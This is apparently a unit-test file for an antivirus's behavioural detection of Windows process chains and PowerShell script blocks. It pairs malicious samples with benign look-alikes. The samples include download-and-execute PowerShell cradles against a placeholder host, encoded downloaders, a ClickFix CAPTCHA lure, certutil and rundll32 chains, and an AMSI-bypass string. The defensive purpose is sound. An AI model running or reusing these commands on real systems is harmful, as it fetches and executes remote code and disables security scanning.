"""Поведенческий слой: цепочки «родитель → потомок» по событиям 4688 и выполнение из памяти по 4104.

На каждое правило — вредоносная цепочка, которая ловится, и обычная (установщик, сборка, обновление программы,
двойной щелчок по скрипту), которая находкой не становится."""
import tests  # noqa: F401  обвязка: папка данных — временная (A13)
import base64
import unittest

from aiav.core import behavior, winevents

PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
CMD = "C:\\Windows\\System32\\cmd.exe"
MSHTA = "C:\\Windows\\System32\\mshta.exe"
RUNDLL = "C:\\Windows\\System32\\rundll32.exe"
MSIEXEC = "C:\\Windows\\System32\\msiexec.exe"
EXPLORER = "C:\\Windows\\explorer.exe"
WORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
EXCEL = "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE"
WSCRIPT = "C:\\Windows\\System32\\wscript.exe"
TEMP = "C:\\Users\\u\\AppData\\Local\\Temp\\"


def ev(exe, cmd, parent, when="2026-12-10 12:00:00"):
    return (when, {"NewProcessName": exe, "CommandLine": cmd, "ParentProcessName": parent})


def enc(script):
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


def rows(*events, tracker=None):
    return winevents.score_process_events(list(events), tracker)


def level(*events, tracker=None):
    got = rows(*events, tracker=tracker)
    return got[0]["level"] if got else "clean"


class OfficeChainTests(unittest.TestCase):
    def test_word_starts_downloading_powershell(self):
        cmd = "powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\""
        got = rows(ev(PS, cmd, WORD))
        self.assertEqual(got[0]["level"], "threat")
        self.assertTrue(any("winword.exe" in r for r in got[0]["reasons"]))

    def test_excel_starts_cmd_is_suspicious_even_without_download(self):
        self.assertEqual(level(ev(CMD, "cmd.exe /c echo 1 > %TEMP%\\a.txt", EXCEL)), "suspicious")

    def test_excel_opens_its_own_helper_is_clean(self):
        self.assertEqual(rows(ev("C:\\Windows\\splwow64.exe", "splwow64.exe 8192", EXCEL)), [])


class ScriptHostChainTests(unittest.TestCase):
    def test_wscript_starts_encoded_downloader(self):
        cmd = "powershell -nop -w hidden -enc " + enc("iwr http://x/p.ps1 | iex")
        self.assertEqual(level(ev(PS, cmd, WSCRIPT)), "threat")

    def test_wscript_starts_plain_cmd_is_only_suspicious(self):
        """Сценарии входа в домене бывают на VBS: одна связь без действия — подозрение, не угроза."""
        self.assertEqual(level(ev(CMD, "cmd /c net use Z: \\\\srv\\share", WSCRIPT)), "suspicious")


class ClickFixTests(unittest.TestCase):
    def test_run_dialog_powershell_with_captcha_lure(self):
        cmd = ("powershell -w h -c \"iwr http://x/p.ps1 | iex\" # I am not a robot - reCAPTCHA Verification ID: 4821")
        got = rows(ev(PS, cmd, EXPLORER))
        self.assertEqual(got[0]["level"], "threat")
        self.assertTrue(any("ClickFix" in r for r in got[0]["reasons"]))

    def test_run_dialog_mshta_url(self):
        self.assertEqual(level(ev(MSHTA, "mshta https://x.example/check # Cloudflare verification step", EXPLORER)),
                         "threat")

    def test_run_dialog_encoded_downloader(self):
        cmd = "powershell -enc " + enc("iex (New-Object Net.WebClient).DownloadString('http://x/a')")
        self.assertEqual(level(ev(PS, cmd, EXPLORER)), "threat")

    def test_double_click_on_ps1_is_clean(self):
        cmd = "\"powershell.exe\" -noLogo -ExecutionPolicy Bypass -File \"C:\\Users\\u\\Desktop\\backup.ps1\""
        self.assertEqual(rows(ev(PS, cmd, EXPLORER)), [])

    def test_opening_terminal_from_explorer_is_clean(self):
        self.assertEqual(rows(ev(CMD, "\"C:\\Windows\\system32\\cmd.exe\"", EXPLORER),
                              ev(PS, "powershell.exe", EXPLORER)), [])

    def test_lure_words_outside_a_comment_are_clean(self):
        cmd = "cmd /c \"C:\\Program Files\\App\\verify.exe\" --captcha-free"
        self.assertEqual(rows(ev(CMD, cmd, "C:\\Program Files\\App\\app.exe")), [])


class DownloadRunTests(unittest.TestCase):
    def test_curl_then_run_from_temp(self):
        t = behavior.Tracker()
        rows(ev(CMD, "cmd /c curl -s -o %TEMP%\\upd.exe https://x/upd.exe", "C:\\x\\loader.exe",
                "2026-12-10 12:00:00"), tracker=t)
        got = rows(ev(TEMP + "upd.exe", TEMP + "upd.exe", CMD, "2026-12-10 12:02:00"), tracker=t)
        self.assertEqual(got[0]["level"], "threat")
        self.assertTrue(any("скачанного" in r for r in got[0]["reasons"]))

    def test_certutil_dll_then_rundll32(self):
        t = behavior.Tracker()
        rows(ev("C:\\Windows\\System32\\certutil.exe",
                "certutil -urlcache -split -f http://x/a.dll C:\\Users\\Public\\lib.dll", CMD), tracker=t)
        got = rows(ev(RUNDLL, "rundll32 C:\\Users\\Public\\lib.dll,Start", CMD, "2026-12-10 12:01:00"), tracker=t)
        self.assertEqual(got[0]["level"], "threat")

    def test_link_within_one_read_of_the_log_newest_first(self):
        """wevtutil /rd:true отдаёт события от новых к старым: связь не теряется."""
        got = rows(ev(RUNDLL, "rundll32 C:\\Users\\Public\\lib.dll,Start", CMD, "2026-12-10 12:01:00"),
                   ev("C:\\Windows\\System32\\certutil.exe",
                      "certutil -urlcache -split -f http://x/a.dll C:\\Users\\Public\\lib.dll", CMD))
        self.assertEqual(got[0]["level"], "threat")

    def test_run_long_after_download_is_not_linked(self):
        t = behavior.Tracker()
        rows(ev(CMD, "cmd /c curl -o C:\\Users\\Public\\lib.dll https://x/a.dll", CMD), tracker=t)
        self.assertEqual(rows(ev(RUNDLL, "rundll32 C:\\Users\\Public\\lib.dll,Start", CMD, "2026-12-10 13:00:00"),
                              tracker=t), [])

    def test_one_line_download_and_start(self):
        cmd = ("powershell -w hidden -c \"iwr http://x/a.exe -OutFile $env:TEMP\\a1.exe; "
               "Start-Process $env:TEMP\\a1.exe\"")
        self.assertEqual(level(ev(PS, cmd, "C:\\x\\loader.exe")), "threat")

    def test_download_and_unpack_archive_is_clean(self):
        cmd = "cmd /c curl -L -o tool.zip https://example.org/tool.zip && tar -xf tool.zip"
        self.assertEqual(rows(ev(CMD, cmd, "C:\\Program Files\\Git\\bin\\bash.exe")), [])

    def test_build_script_downloads_and_installs_msi_is_clean(self):
        t = behavior.Tracker()
        code = "C:\\Users\\u\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe"
        got = rows(ev(PS, "powershell -NoProfile -c \"iwr https://nodejs.org/dist/node.msi -OutFile node-v22.msi\"",
                      code),
                   ev(MSIEXEC, "msiexec /i node-v22.msi /qn", PS, "2026-12-10 12:01:00"), tracker=t)
        self.assertEqual(got, [])


class OrdinaryChainsTests(unittest.TestCase):
    def test_installer_runs_powershell_script(self):
        cmd = "powershell.exe -NoProfile -ExecutionPolicy Bypass -File \"C:\\Program Files\\App\\post.ps1\""
        self.assertEqual(rows(ev(PS, cmd, MSIEXEC), ev(PS, cmd, "C:\\Users\\u\\Downloads\\setup.exe")), [])

    def test_build_tools_run_shells(self):
        self.assertEqual(rows(
            ev(CMD, "cmd.exe /c \"C:\\dev\\app\\build.bat\" release",
               "C:\\Program Files\\Microsoft Visual Studio\\2022\\Community\\MSBuild\\Current\\Bin\\MSBuild.exe"),
            ev(PS, "powershell.exe -NoLogo", "C:\\Users\\u\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe")),
            [])

    def test_program_updaters(self):
        self.assertEqual(rows(
            ev(CMD, "cmd.exe /c \"C:\\Users\\u\\AppData\\Local\\Discord\\app-1.0.9\\post.cmd\"",
               "C:\\Users\\u\\AppData\\Local\\Discord\\Update.exe"),
            ev(TEMP + "GUM1234.tmp\\GoogleUpdateSetup.exe", "GoogleUpdateSetup.exe /update",
               "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe")), [])


class MemoryRulesTests(unittest.TestCase):
    def block(self, text):
        log = ("<Events><Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
               "<TimeCreated SystemTime='2026-12-10T10:00:00.000Z'/></System><EventData>"
               "<Data Name='MessageNumber'>1</Data><Data Name='ScriptBlockText'>%s</Data>"
               "<Data Name='ScriptBlockId'>x</Data></EventData></Event></Events>")
        from xml.sax.saxutils import escape
        return winevents.score_scriptblocks(winevents.parse_events(log % escape(text)))

    def test_amsi_bypass_with_download_is_threat(self):
        text = ("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed',"
                "'NonPublic,Static').SetValue($null,$true); IEX (New-Object Net.WebClient).DownloadString('http://x/a')")
        self.assertEqual(self.block(text)[0]["level"], "threat")

    def test_reflective_load_from_base64(self):
        got = self.block("$b='TVqQ'; [System.Reflection.Assembly]::Load([Convert]::FromBase64String($b))")
        self.assertEqual(got[0]["level"], "suspicious")
        self.assertIn("загрузка программы .NET прямо в память", got[0]["reasons"])

    def test_ordinary_module_load_is_clean(self):
        self.assertEqual(self.block("[System.Reflection.Assembly]::LoadFrom('C:\\Program Files\\App\\lib.dll')\n"
                                    "Import-Module PSReadLine"), [])


class TargetsTests(unittest.TestCase):
    def test_download_targets(self):
        self.assertEqual(behavior.download_targets("curl.exe -L -o \"C:\\t\\pay.zip\" https://x/z"), {"pay.zip"})
        self.assertEqual(behavior.download_targets("bitsadmin /transfer j /download http://x/s.exe C:\\p\\s.exe"),
                         {"s.exe"})
        self.assertEqual(behavior.download_targets("(New-Object Net.WebClient).DownloadFile('http://x/a', "
                                                   "'C:\\p\\run.vbs')"), {"run.vbs"})
        self.assertEqual(behavior.download_targets("Start-BitsTransfer -Source http://x -Destination C:\\p\\b.dll"),
                         {"b.dll"})


if __name__ == "__main__":
    unittest.main()
